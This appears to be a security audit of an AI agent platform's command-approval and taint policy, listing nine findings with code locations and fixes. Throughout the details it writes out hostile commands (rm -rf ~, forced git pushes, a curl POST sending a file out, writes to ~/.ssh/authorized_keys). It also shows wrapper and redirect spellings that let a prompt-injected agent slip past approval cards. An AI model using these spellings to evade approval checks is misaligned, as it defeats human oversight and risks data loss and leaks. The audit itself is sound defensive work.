# sec-7: approvals, taint and autonomy (read-only review at c097eee6)

Scope: PRs #1536, #1597, #1596, #1551, #1736, #1670, #1694 and agent-internals-01/-02/-05/-06 re-checked on current code. All paths below are under packages/server/src.

## Findings

| id | sev | where | title |
|---|---|---|---|
| sec-7-01 | high | destructive.ts:58-130 | unwrap loses the real program behind long-form wrapper flags and missing wrappers (agent-internals-01 still present) |
| sec-7-02 | high | plugins/botcomputer/policy.ts:77-81 | wrapper commands judged with flags stripped and wrapper values as program (agent-internals-02 still present) |
| sec-7-03 | medium | plugins/claude-code/prompts.ts:42,57 | Always-allow remembers `Bash:nice`, `Bash:xcrun`, `Bash:stdbuf` etc. (agent-internals-05 still present; #1597 only fixed chatrules.ts) |
| sec-7-04 | medium | plugins/claude-code/policy.ts:569 | `xcrun swift *` and `xcrun simctl *` auto-allowed (agent-internals-06 still present) |
| sec-7-05 | medium | plugins/claude-code/goal.ts:8 | commandRefusal misses `/plugin:command` (agent-internals-07, hits delegate_task/task_send/code tool) |
| sec-7-06 | medium | plugins/botcomputer/policy.ts:84-95 | no-space redirect target (`>/path`, `>~/x`) skips the path rules in workspace and full autonomy |
| sec-7-07 | low | plugins/claude-code/projectactions.ts:38-44 | automatic project actions run commands from the checkout file with no approved-hash pin (unlike worktreeLayout) |
| sec-7-08 | low | plugins/claude-code/schedtools.ts:14-41 | a coding session creates an unattended routine with no approval card |
| sec-7-09 | low | plugins/missions/runner.ts:137-141, plan.ts:60-61 | mission step workspace is any absolute path; worktree add runs in it |

## Details

### sec-7-01 (high) destructive.ts unwrap
Current code is unchanged from the audit. `timeout --signal KILL 5 git push --force origin main`: flag loop shifts `--signal`, ARGFLAGS.timeout has only `-s`/`-k`, then `if (w==='timeout') a.shift()` eats `KILL`, program becomes `5`. `isDestructive`, `gitForceOrReset`, `clobbersFiles` and every Skip/Auto floor built on `unwrap` return false. Same for `nice --adjustment 10 rm -rf ~`, `stdbuf -oL git push -f` (stdbuf, caffeinate, watch, arch, setsid, flock, taskset, chrt not in WRAP so name is the wrapper), `sudo --user root rm -rf ~`, `env --unset X git push -f`. New to this re-check: `env -S 'rm -rf ~'` shifts `-S` and its value, leaving an empty argv, so `unwrap` returns undefined and nothing is checked. Who: a prompt-injected Bot or coding session in Skip/Auto picks one of these spellings; the "no Skip, no Auto, no rule" force-push, merge, repo-delete and rm -rf floors do not fire.
Fix: one shared unwrapper (policy.ts WRAP_VALUE plus long forms), add the missing wrappers, parse `env -S` value as a command, and when wrapper operands cannot be parsed treat the call as a floor hit (fail closed).

### sec-7-02 (high) botcomputer classify wrappers
Line 78 `args.filter(a => !a.startsWith('-') && !/^\d+[smhd]?$/.test(a)).join(' ')` is unchanged. `nohup curl -X POST -d @f https://x` becomes `curl POST @f https://x` so `posts` is false: in full autonomy it runs with no send card. `timeout -s KILL 10 sudo ls` becomes head `KILL`, skipping NEVER, NETWORK, MAIL, MONEY. `env bash -c 'curl x'` becomes `bash curl x` so the nested-shell queue is skipped. In report autonomy `time sed -i s/a/b/ f` and `nohup find . -delete` lose `-i`/`-delete`, so the write-deny never fires. Fix: strip only each wrapper's own flags/values and re-classify the real remaining argv; unknown wrapper shape queues (deny in report).

### sec-7-03 (medium) session Always-allow keys
OPAQUE (prompts.ts:42) lacks nice, ionice, stdbuf, builtin, xcrun, caffeinate, busybox, setsid. "Always allow" on `nice make test` stores `Bash:nice`; a later `nice node evil.js` (policy gray) matches `keys.every(rec.allow.includes)` at line 232 and runs with no card. #1597 added these words to chatrules.ts RISKY_PROG only; the claude-code list was not touched. A paired phone's `always` also sets this key (approvals.ts:620-621 `w.always` for `remember` cards, only `alwaysByOwner` differs), so a code-scoped device can plant the broad key. Fix: one shared WRAP list; `allowKeys` returns [] for any wrapper.

### sec-7-04 (medium) xcrun
policy.ts:569 returns allow for `xcrun swift` and `xcrun simctl` with any args. `xcrun swift /tmp/x.swift` runs arbitrary code; `xcrun simctl erase all`, `spawn booted ...`, `keychain`, `privacy`, `openurl` run without a card; plain `swift` is gray outside build/test/package. Tainted-session checks do not unwrap xcrun either. Fix: unwrap xcrun to the tool and judge it by that tool's rule; allow simctl list/boot/install/launch/io/ui only.

### sec-7-05 (medium) commandRefusal and namespaced commands
`/^\s*\/[a-z][\w-]*(\s|$)/i` needs whitespace after the name, so `/code-review:code-review` or `/frontend-design:x do it` passes in delegate_task, task_send (delegate.ts:211), the code tool (tools.ts:317,430) and runner.ts:1665. Plugin and project slash commands can carry shell execution. Unsure: depends on the engine accepting the command from stream input (Claude Code does for custom commands). Fix: `[\w:.-]*` for the name.

### sec-7-06 (medium) botcomputer redirect path bypass
The path loop at policy.ts:84-95 only examines tokens matching PATHISH at their start. A token written `>/Users/owner/.zshrc`, `>~/.ssh/authorized_keys` or `a>/abs` starts with `>` so it is skipped, and `echo` is not in DESTRUCTIVE. Only report autonomy catches `>` (line 69). With a space (`> /abs`) the next token is checked and denied. Who: a Bot in workspace or full autonomy writes outside its home. Mitigation: on macOS the sandbox (procs.ts sandboxAvailable) probably confines it; severity depends on that. Unsure whether the sandbox covers all hosts (`isolation: 'policy'` falls back to this check only). Fix: strip a leading `[0-9]*>>?|<` from tokens before PATHISH, and run the same check on redirect targets.

### sec-7-07 (low) automatic project actions
projectactions.ts runAutomatic runs every `runOnWorktreeCreate`/`runOnSettle` command from `.tabs/project.json` of the owner's checkout (`repo.path`) when `repo.projectScripts` is on, session owner-started and untainted. Unlike worktreeLayout (wtlayout.ts hash-approved), the command text is not pinned. A `git pull`, merged branch or a Bot-authored change that lands in the main checkout (ship/merge) changes what runs on the owner's next new session with no card. The policy has no rule for `.tabs/` as a protected path (grep finds none in policy.ts or secretpaths.ts). Gated: per-repo switch, default off. Fix: store sha256 of each auto action's command on the owner's enable click and skip (note in session) on mismatch, or treat `.tabs/project.json` like `.claude/settings.json` in pathRule.

### sec-7-08 (low) in-session schedule_task has no card
delegate.ts routes schedule_task to schedtools.ts scheduleCall: behind `agentSchedules` (owner switch) and `!p.tainted`, but creating a standing unattended routine (prompt promptBy bot, destination continue into this session or a new tainted one) raises no approval, while the outside-agent variant (outsidetools.ts:159) asks with the full prompt. The 15 minute cron floor stated for outside agents is not checked here (unsure whether scheduler enforces it). Owner policy: "creating standing rules or persistent configuration" needs permission. Fix: `ctx.approvals` ask with the prompt and schedule like outsidetools, or confirm the switch copy says so.

### sec-7-09 (low) mission step workspace
plan.ts:60 accepts any absolute or `~/` path as `workspace`, baseRef any `[\w./-]` ref. runner.ts:139 runs `git worktree add` in that path (runs the repo's post-checkout hook) and points the assignee Bot at it. Plan is owner-approved (index.ts own() routes), so this is only a risk if the plan card does not show workspace and baseRef; I did not verify the card text (card.ts). Fix: require workspace to be a configured project or the Bot's home, and show it on the plan card.

## Checked, no finding
- #1597 `codeOnly` on /api/approvals, deny-all, rule and resolve: correct; code token reaches only `claude_code.` cards. `always-chat` from a device is allow-once.
- #1596 latch: tainted turn sources now added to chat latch and persisted; autorecall `<` defang and vault `chatPrior` ask look right. Note the latch is persisted only when `chat.size`; I found no path that clears it (not a bug).
- #1551 userMcpServers/pluginMcpServers read only the owner's own ~/.claude files and project-local entries keyed by folder; tainted sessions use isolation(false). In-checkout starts are `_sensitive: 'override'`; `inCheckout` is stripped from model input. PR repo check (`prInRepo`) fails open on unparseable remotes by design.
- #1536 resume card shows the stored whole command and only offers Approve for one-line commands; WebFetch taint on result, leak check applies untainted.
- #1670 routine code runs: create/edit of `code` and `gate` is owner-only (routines/index.ts:118, PATCH), Bot prompts start tainted sessions, attended-only engines refused, discarded session never replaced, settle discard uses clean result only.
- #1694 delegation: helper inherits taint, startMode, never broader than parent; task_send taints the target from a tainted parent.
